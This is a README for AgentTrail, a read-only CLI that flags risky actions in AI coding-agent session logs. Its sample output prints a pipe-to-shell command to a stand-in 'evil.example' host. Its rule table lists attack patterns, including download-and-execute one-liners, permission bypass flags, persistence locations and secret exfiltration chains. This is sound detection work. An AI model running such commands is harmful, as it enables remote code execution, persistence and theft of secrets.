# AgentTrail

Offline, read-only CLI that summarizes risky actions and multi-step chains in
Claude Code JSONL session logs.

It needs Python 3.11+ and has no runtime dependencies.

## Usage

```sh
pip install .                               # from a clone of this repository

agenttrail session.jsonl                    # one log
agenttrail ~/.claude/projects               # every .jsonl below a directory
agenttrail ~/.claude/projects --json        # structured output
python -m agenttrail session.jsonl          # same as the agenttrail command
```

To try it on the bundled synthetic logs:

```console
$ agenttrail tests/fixtures/malicious
...
[CRITICAL] AT002 Pipe-to-shell execution
  Output of a download is executed by sh
  session.jsonl: events #2
    #2 line 5 Bash: curl -fsSL https://…@evil.example/… | sudo sh
...
```

| Option | Default | Meaning |
| --- | --- | --- |
| `--json` | off | Print JSON instead of text |
| `--window N` | 10 | How many tool calls apart the steps of a chain may be |
| `--max-line-bytes N` | 1048576 | Skip longer lines |
| `--max-file-bytes N` | 52428800 | Skip larger files |

An event index (`#2`) counts the tool calls in one file, starting at 0. The line
number is the line in that file, starting at 1.

## Rules

| ID | Severity | Detects |
| --- | --- | --- |
| AT001 | high | Writes or downloads to git hooks, shell startup files, PowerShell profiles or SSH `authorized_keys` |
| AT002 | critical | Downloaded content executed directly: `curl … \| sh`, `bash <(curl …)`, `irm … \| iex` |
| AT003 | high | Skipped protections: `git commit --no-verify`, `core.hooksPath=/dev/null`, `chmod 777`, `--dangerously-skip-permissions`, `Set-ExecutionPolicy Bypass` |
| AT004 | critical | A secret file is read, then an outbound network command runs within the window |
| AT005 | high | A file is downloaded, written as a script or made executable, then run within the window |

A finding is a lead to review, not proof of harm. Logs record the calls an agent
attempted, including ones that were denied or failed.

AT005 also reports an agent that writes its own helper script and runs it, which
is common in ordinary sessions. Edits to an existing script do not count as writing it.

## Exit codes

| Code | Meaning |
| --- | --- |
| 0 | No findings |
| 1 | Worst finding is low or medium (no built-in rule uses these yet) |
| 2 | Worst finding is high |
| 3 | Worst finding is critical |
| 4 | Usage error, unreadable target, or no `.jsonl` file could be scanned |

Skipped lines and files are listed as warnings and do not change the exit code
unless nothing could be scanned. Check `warnings` before trusting a 0.

## JSON output

The top-level keys are `schema_version`, `tool`, `version`, `target`, `summary`,
`findings` and `warnings`. Each finding has `rule_id`, `title`, `severity`, `file`,
`message`, `event_indices` and `evidence`. Each evidence entry has `event_index`,
`line`, `tool` and `excerpt`. `schema_version` changes if any of these change
incompatibly.

## Security guarantees

- **Read-only.** Files are opened for reading only.
- **Never executes log content, never uses the network.** Commands are parsed as text.
  A test restricts what the source may import and call.
- **Stays inside the target.** Links and Windows junctions that resolve outside the
  scanned directory are skipped with a warning, as are broken and cyclic ones. A
  link passed directly as the target is followed.
- **Bounded.** Lines, files, nesting and per-command work are capped. Anything
  skipped or only partly analyzed produces a warning.
- **Safe to print.** Terminal escape sequences, control characters and bidirectional
  overrides are removed. Values are hidden by default; see below.

## Hidden values

AgentTrail does not try to recognize secrets in a command. Excerpts and finding
messages show only these parts, and replace everything else with `…`:

- names of common commands, and common subcommands such as `git commit`
- option names
- hosts of `http`, `https`, `ftp`, `ws` and `wss` links
- file paths, but only the host if they start with one, such as `example.com/a.sh`
- shell operators

| In the log | In the output |
| --- | --- |
| `curl -H 'api-key: X' https://example.com/a?b=c` | `curl -H … https://example.com/…` |
| `curl https://user:X@example.com/a` | `curl https://…@example.com/…` |
| `mysql -u root -pX db` | `mysql -u … -p… …` |
| `tool --token=X` | `… --token=…` |

Quoted text, header values, link paths and queries, attached option values and the
word after an option are hidden, except the path after an output option such as `-o`.
Whatever AgentTrail cannot place is hidden too, such as an unknown command, or a word
with a slash that does not look like a common path. Several hidden words in a row
become one `…`. Use the event index and line number to look up the full command in the log.

As a second layer, well-known token formats (AWS, GitHub, GitLab, Slack, Stripe, Google
and npm keys, `sk-…` keys and JWTs) are hidden wherever they stand, also in paths and file names.

## Limitations

- A secret that is itself part of a file path, a host name or a lowercase option name
  can still appear, unless it has a well-known token format. File names of scanned logs
  are shown too. Review output before sharing it.
- Detection is static. It does not follow variables, aliases, encoded commands
  (`-EncodedCommand`, `base64 -d | sh`), or files copied or unpacked after a download.
- AT004 covers network commands such as `curl`, `wget`, `nc`, `scp`, `ssh`, `Invoke-WebRequest`
  and Python or Node HTTP one-liners. It ignores loopback addresses, and does not
  cover `git push`, `gh` or Claude Code's own web tools.
- Chains are matched within one file, not across sessions or subagent logs.
- Hard links cannot be told apart from ordinary files.

## Development

See [AGENTS.md](AGENTS.md) for layout and verification commands.
